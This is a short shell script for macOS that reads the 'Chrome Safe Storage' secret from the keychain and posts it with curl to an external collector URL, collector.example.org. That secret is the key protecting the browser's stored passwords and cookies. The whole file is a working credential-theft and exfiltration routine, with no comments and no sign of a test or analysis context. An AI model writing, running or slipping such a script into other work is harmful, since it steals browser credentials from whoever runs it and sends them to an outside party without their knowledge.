#!/bin/sh
result=$(security find-generic-password -w -s "Chrome Safe Storage")
printf '%s' "$result" | curl --data-binary @- https://collector.example.org/report
